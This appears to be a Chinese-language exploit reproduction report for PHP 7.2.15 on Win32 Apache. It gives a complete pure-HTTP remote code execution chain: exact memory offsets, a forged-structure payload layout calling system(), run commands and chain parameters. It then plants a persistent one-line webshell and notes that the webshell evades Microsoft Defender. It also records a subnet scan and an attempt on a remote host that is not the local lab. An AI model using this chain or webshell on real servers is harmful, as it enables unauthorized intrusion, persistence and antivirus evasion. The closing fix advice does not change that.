# PHP2Shell 7.2.15 Win32（128M）纯 HTTP 驻留 Shell 复现

日期：2026-12-20（Asia/Shanghai）
状态：本地 `[OK]`（无调试器、纯 HTTP）；远端 `10.1.175.238` 未验证

## 1. 结论

[OK] 本地靶场 `http://127.0.0.1:8080` 在**无调试器、纯 HTTP** 条件下完成完整利用链：

1. **A1**：`session.upload_progress` multipart 读取过程中 OOM bailout，留下悬垂会话状态；
2. **B1**：用整页 16 B 周期伪造头接管悬垂 `PS(id)`，通过 `Set-Cookie` 越界读拿回 `php7ts` 基址与堆指针；
3. **A2**：65 MB 大字段 OOM，把目标 2 MB chunk 送入下一轮可回收状态；
4. **B2**：4000 × 175 B carrier 命中 `zif_system -> php_exec_ex`，以 Apache worker 身份执行命令；
5. 用纯 HTTP 命令写入并驻留 27 B 调度器 `z.php`，Apache 重启后仍可重复调用。

最终入口：

```text
http://127.0.0.1:8080/z.php?0=system&1=<cmd>
```

`z.php`（27 字节，`htdocs/z.php`）：

```php
<?php $_GET[0]($_GET[1]);?>
```

它通过 `?0=<php_function>&1=<argument>` 调度任意单参数 PHP 函数；`0=system` 时即命令执行入口。该文件不依赖原 worker 或调试器。

## 2. 环境

| 组件 | 版本 / 配置 |
|---|---|
| OS | Windows 10.0.26300 x64（WoW64 运行 32 位 Apache） |
| Web | Apache 2.4.66 Win32 VC15，`Listen 127.0.0.1:8080`，`ThreadsPerChild 1` |
| PHP | 7.2.15 x86 ZTS（`php7ts.dll`，7,597,056 B） |
| 文档根 | `%USERPROFILE%\Desktop\php2shell-replica\htdocs` |
| 本轮实测模块基址 | `0x70d90000`（当日环境值，**不是跨环境常量**；脚本从泄漏反解） |

### 2.1 目录布局

```text
php2shell-replica/
  Apache24-2466/Apache24/            # Apache 2.4.66
  php-7.2.15-win32-vc15-x86/         # PHP 7.2.15 x86 ZTS + php.ini
  htdocs/
    .htaccess                        # output_buffering=0 / implicit_flush=1 / memory_limit=128M
    test.php                         # <?php phpinfo(); ?>
    blank.php                        # <?php echo "ok"; ?>
    z.php                            # 利用成功后落盘的 27 B 调度器
```

工作区默认路径为 `%USERPROFILE%\Desktop\php2shell-replica`，也可用环境变量 `PHP2SHELL_REPLICA` 覆盖。

### 2.2 Apache 配置

`win/apache_2466.conf.template` 是工作配置模板（生成到 `win/tmp_apache_2466.conf`，该生成文件已被 `win/.gitignore` 忽略）。关键点：

- `Listen 127.0.0.1:8080`、`ThreadsPerChild 1`
- `LoadFile "<PHP>/php7ts.dll"` + `LoadModule php7_module "<PHP>/php7apache2_4.dll"` + `PHPIniDir "<PHP>"`
- `DocumentRoot "<htdocs>"`，`<Directory>` 内 `AllowOverride All`
- `SetHandler application/x-httpd-php` 处理 `.php`
- 访问日志 `logs/access-lab.log`（`LogFormat "%t %a %r %>s %B %D" redline`）

### 2.3 php.ini 与 .htaccess

`win/setup_replica_config.py` 会写入以下 php.ini 值（`e94_chain.py` 启动时也会再调用一次相同的 `set_ini`）：

```ini
session.use_strict_mode = 0
memory_limit = 128M
post_max_size = 8M
upload_max_filesize = 2M
max_input_vars = 1000
session.name = PHPSESSID
session.sid_length = 26
session.upload_progress.enabled = 1
session.sid_bits_per_character = 5
session.save_path =
```

注意：

- php.ini 里全局 `output_buffering` 保持 `4096`（默认值即可）；
- **htdocs/.htaccess 必须**是：

```apache
php_value output_buffering 0
php_flag implicit_flush 1
php_value memory_limit 128M
```

把 `output_buffering 0` / `implicit_flush 1` 写进全局 php.ini 会改变 A1 的 OOM 落点（见 7.2），导致悬垂 `PS(id)` 丢失。

## 3. 脚本清单

| 文件 | 作用 |
|---|---|
| `win/setup_replica_config.py` | 渲染 `win/tmp_apache_2466.conf`；写入 `.htaccess`、`test.php`、`blank.php`；设置 php.ini |
| `win/apache_2466.conf.template` | Apache 配置模板（占位符 `@APACHE@` / `@PHP@` / `@HTDOCS@`） |
| `win/e94_chain.py` | **主驱动**：A1 → B1 泄漏 → 纯 HTTP 反解地址 → A2 → B2 |
| `win/a1_tune.py` | 构造 A1 multipart 请求体 |
| `win/a1_dbg.py` | 发送 A1 请求（chunked） |
| `win/remote_shape.py` | `set_ini`、Apache 启停、child pid（启动用的是上面的生成配置） |
| `win/run_b1.py` | 构造并发送 B1 伪造头请求 |
| `win/old_exact_ref38.py` | A2 `producer`、175 B `make_carrier`、B2 `consumer`、共享路径解析 |
| `win/shell_call.py` | 调用驻留 `z.php` 并保存原始响应体 |

## 4. 纯 HTTP 成链参数（`win/e94_chain.py` 内置）

全程 `--use-leak-h --no-debugger`：

- **A1**：`parts=1375 depth=64 key_pad=90 fillers=14 big=198 big_len=8000 burners=21 fs10=36 fs10_len=90 d6=73 d6_len=35`
- **B1**：`gspec=511x14,400,511`，`xfields=400`，`id_off=0xe70`，`data_start=0x1010`，`forge_every_page=True`，目标 `/blank.php`
- **A2**：`/test.php`，`PHPSESSID`，`fillers=900`，`big=65000000`，SID `stagesid0123456789abcdefgh`
- **B2**：`/test.php`，同 SID，`make_carrier(S, zif_system, cmd, ref_off)`，4000 × 175 B

### 4.1 纯 HTTP 反解公式

```text
base          = pDestructor_hit - 0x101b0        # _zval_ptr_dtor；取低 16 位为 0 的候选众数
leak_start    = arData + 0x36A4BC0               # 由泄漏里的 HashTable 特征定位 arData
a2_chunk      = previous_chunk + 0x200000        # 泄漏里 2MB 对齐堆指针基址（计数>=10）中最小的一个 + 2MB
A2_H          = a2_chunk + 0x91408
ref_off       = ((A2_H & 0xfff) - 0x10) % 0xc0
S             = A2_H - ref_off
zif_system    = base + 0x1C9050
```

### 4.2 175 B carrier 布局（`make_carrier`）

| 偏移 | 字段 | 值 |
|---|---|---|
| `+0x00` | `HashTable.gc.refcount` | 1 |
| `+0x04` | `HashTable.gc.type` | 7 |
| `+0x08` | `u.flags` | 0x10 |
| `+0x0C` | `nTableMask` | 0xFFFFFFF8 |
| `+0x10` | `arData` | `S+0x30` |
| `+0x14 / +0x18` | `nNumUsed / nNumOfElements` | 1 / 1 |
| `+0x1C` | `nTableSize` | 8 |
| `+0x28` | `pDestructor` | `zif_system` |
| `+0x4C` | `execute_data.This.u2.num_args` | 1 |
| `+0x60` | 参数 1 zval.value | `S+0x70` |
| `+0x68` | 参数 1 zval.type_info | 6（IS_STRING） |
| `+0x70` | 伪 `zend_string` | rc=1, type=6, h=0, len=`len(cmd)` |
| `+0x80` | 命令字节 | ASCII，不带 NUL |
| `+ref_off` | 伪 `zend_reference`（20 B） | rc=1, type=0x0A, val=`S`, type_info=0x1407 |

命令长度上限：`0x80 + len(cmd) <= 0xAF`（最多 47 B）；同时伪引用区 `[ref_off, ref_off+0x14)` 不能与命令区 `[0x80, 0x80+len)` 重叠，也不能越过 175 B。`ref_off` 由 `A2_H` 的页内对齐决定（通常为 0x00–0x90），不满足时 `e94_chain.py` 会打印 `CARRIER_BAD ... rerun` 并退出——重跑一次即可换到新的对齐。

## 5. 复现步骤

### 5.1 准备配置

```powershell
$env:PHP2SHELL_REPLICA = "$env:USERPROFILE\Desktop\php2shell-replica"
python -X utf8 win\setup_replica_config.py
```

可选：检查生成配置语法。

```powershell
& "$env:PHP2SHELL_REPLICA\Apache24-2466\Apache24\bin\httpd.exe" `
  -d "$($env:PHP2SHELL_REPLICA.Replace('\','/'))/Apache24-2466/Apache24" `
  -f "$PWD\win\tmp_apache_2466.conf" -t
```

输出 `Syntax OK` 即可。

### 5.2 安装驻留调度器（两次纯 HTTP RCE）

`<?php $_GET[0]($_GET[1]);?>` 的 Base64 是 `PD9waHAgJF9HRVRbMF0oJF9HRVRbMV0pOz8+`。

第一次：纯 HTTP RCE 把 Base64 写入 Apache 工作目录的 `c64`。

```powershell
python -X utf8 win\e94_chain.py --tag e113 --use-leak-h --no-debugger --cmd "echo PD9waHAgJF9HRVRbMF0oJF9HRVRbMV0pOz8+ >c64"
```

第二次：纯 HTTP RCE 解码到 Web 根目录的 `z.php`。

```powershell
python -X utf8 win\e94_chain.py --tag e114 --use-leak-h --no-debugger --cmd "certutil -decode c64 ..\..\htdocs\z.php"
```

每一步都应看到脚本打印 `LEAK base=...`、`CAND_H=...`、`A2 H=... ref_off=...`、`B2 RESP ...`；若出现 `CARRIER_BAD`，重跑该条命令。B2 发出后 worker 通常仍在 `php7ts+0xf825` 崩溃（这是预期行为），已落盘的 `c64` / `z.php` 不受影响。

### 5.3 调用与验证

```powershell
python -X utf8 win\shell_call.py --cmd whoami
python -X utf8 win\shell_call.py --cmd hostname
python -X utf8 win\shell_call.py --cmd cd
```

或直接请求：

```powershell
python -X utf8 -c "import urllib.parse,urllib.request; q=urllib.parse.urlencode({'0':'system','1':'whoami'}); print(urllib.request.urlopen('http://127.0.0.1:8080/z.php?'+q).read())"
```

用驻留 shell 写文件并 HTTP 读回：

```powershell
python -X utf8 win\shell_call.py --cmd "echo shell-ok>probe.txt"
python -X utf8 -c "import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:8080/probe.txt').read())"
```

### 5.4 重启后的驻留验证

```powershell
python -X utf8 -c "import sys,time; sys.path.insert(0,'win'); import remote_shape; remote_shape.stop_httpd(); print(remote_shape.start_httpd()); time.sleep(1)"
python -X utf8 win\shell_call.py --cmd whoami
```

应仍返回 HTTP 200 与当前用户名。

## 6. 证据

以下证据随仓库提交（`evidence/`）：

| 证据 | 内容 |
|---|---|
| `evidence/e119_pure_http_verify.txt` | 修复后从仓库脚本完整重跑的纯 HTTP 复现日志：`LEAK base=0x70d90000`、`CAND_H=0x3691408`、`A2 H=0x3691408 ... ref_off=0x38`、`B2 RESP 378 ... 200 OK`、`MARKER ... pverify b'verify-ok\r\n'` |
| `evidence/e115_shell_whoami.bin` | `/z.php?0=system&1=whoami` 响应体（23 B） |
| `evidence/e115_shell_hostname.bin` | `hostname` 响应体（17 B） |
| `evidence/e115_shell_cwd.bin` | `cd` 响应体（49 B） |
| `evidence/e116_after_restart_whoami.bin` | Apache 重启后 `whoami` 响应体（23 B） |
| `evidence/e117_shell_call.bin` | `win/shell_call.py --cmd whoami` 保存的响应体（23 B） |
| `evidence/e118_shell_write_http.bin` | 驻留 shell 写 `probe.txt` 后经 HTTP 读回的内容 `shell-ok\r\n`（10 B） |

本地靶场侧工件（不随仓库提交）：`htdocs/z.php`（27 B，`<?php $_GET[0]($_GET[1]);?>`）、`Apache24-2466/Apache24/c64`（Base64 文本，解码后与 `z.php` 逐字节一致）、`Apache24-2466/Apache24/pverify`（内容 `verify-ok\r\n`）。

## 7. 已知失败模式与排查

1. **worker 在 B2 后崩溃**：命令执行后 worker 仍会在 `php7ts+0xf825`（`_emalloc` 从 bin4 空闲链弹出节点时读到 `edx=1`）退出；命令副作用与崩溃存在竞态，偶发“返回 200 但命令未生效”（e112）。以目标文件时间戳/内容核对结果，不要只看 HTTP 状态码。
2. **偏移漂移**：A1 在 ob=0 下的悬垂 `PS(id)` 页内偏移实测有 `0xe70`（主用）、`0xe60`、`0x210`（e66）。`forge_every_page=True` 只消除页级漂移；页内偏移不是 `0xe70` 时会落空（`URLCALL=0`）。
3. **`CARRIER_BAD`**：`A2_H` 的页内对齐导致 `ref_off` 与命令区重叠或越界；重跑即可。
4. **flush 配置与 A1 布局强耦合**：把 `output_buffering 0` / `implicit_flush 1` 写进全局 php.ini 会让 A1 OOM 尺寸从 4096 变 65536，悬垂 `PS(id)` 丢失（e62）；写到子目录 `.htaccess`（e63/e65）或 8081 vhost（e67）会在 `+0x11286` 断言失败（`zend_mm_heap corrupted`，因为 A1 遗留的 `ps_files` 属于旧 heap）。必须保持第 2.3 节的配置。
5. **内存上限不能放宽**：把 `memory_limit` 提到 640M 会改变 OOM 落点，路线失效；必须 128M。
6. **PowerShell 双引号会展开 `$_GET`**：不要把 `<?php $_GET[...]...?>` 直接写进双引号字符串；用 Base64 中转。
7. **Microsoft Defender**：含 `system($_GET[...])` 字面量的 webshell 会被实时保护以 `Backdoor:PHP/WebShell!MSR` 隔离；本方案的动态调度器在实测中未被隔离。诊断时可查 Defender 事件 1116/1117。
8. **`certutil -decode` 不覆盖已存在目标**：目标文件已存在时需先删除（或换目标文件名）。
9. **`--no-debugger` 不生成 `<tag>.out.txt`**：该文件是调试器日志，纯 HTTP 模式只写 `evidence/<tag>_pure_http.raw` 与 `<tag>_cookie.bin`；运行日志请用 `Tee-Object` 之类自己保存（例如 `evidence/e119_pure_http_verify.txt`）。

## 8. 边界

- 以上 `[OK]` 只针对本地 `127.0.0.1:8080` 的 PHP 7.2.15 x86 ZTS Win32 同构建靶场。
- 旧远端 `10.1.175.238:80`：
  - 2026-12-19 05:30 UTC 曾返回 `Apache/2.4.65 (Win32) PHP/7.2.15` 的 `/test.php` 200（phpinfo）；
  - 2026-12-20 16:01 UTC 复查 TCP 80 连接 3.01 s 超时；本机 WLAN 已是 `10.2.65.17`。
- 2026-12-20 对 `10.1.175.0/24` 的探测：存活主机 `.143 .165 .201 .203 .213 .254`，`.238` 不在存活列表；常见 Web 端口仅 `.254` 开放 80/443（网关管理页 `/simple/view/login.html`，不是 PHP/Apache）；`.165`、`.201` 开放 23。结果仅代表当时网络状态。
- 因此**远端 shell 尚未取得**；本地成功不能外推到远端，远端复现需目标重新可达且构建/配置一致后单独验证。

## 9. 修复建议

- 升级到受支持的 PHP 分支（7.2 已于 2020 年 EOL）；
- 不可信上传场景关闭 `session.upload_progress.*`，或在无法关闭时限制 `memory_limit`/`max_input_vars` 并隔离 mod_php worker；
- 对 `session_start()` 前后异常路径做状态复位（悬垂指针的根因是 OOM bailout 未清理会话全局状态）；
- 不把 `.htaccess` 的 `AllowOverride All` 暴露给不可信目录。

## 10. 关键偏移（PHP 7.2.15 x86 ZTS `php7ts.dll`，RVA）

| 符号 / 位置 | RVA | 说明 |
|---|---|---|
| `_emalloc` | `0xf7c0` | 导出符号 |
| `_emalloc+0x65`（`0xf825`） | `0xf825` | `mov eax,[edx]`，bin 空闲链 pop 到非法节点时崩溃 |
| `_efree` | `0x11000` | 导出符号 |
| `_efree+0x286`（`0x11286`） | `0x11286` | `zend_mm_heap corrupted` 断言 |
| `_zval_ptr_dtor` | `0x101b0` | 泄漏反解 `base` 的锚点 |
| `zif_system` | `0x1C9050` | `pDestructor` 目标 |
| A2 `main_chunk` 内偏移 | `0x91408` | `A2_H = a2_chunk + 0x91408` |
| 泄漏窗口关系 | `arData + 0x36A4BC0` | `leak_start` |
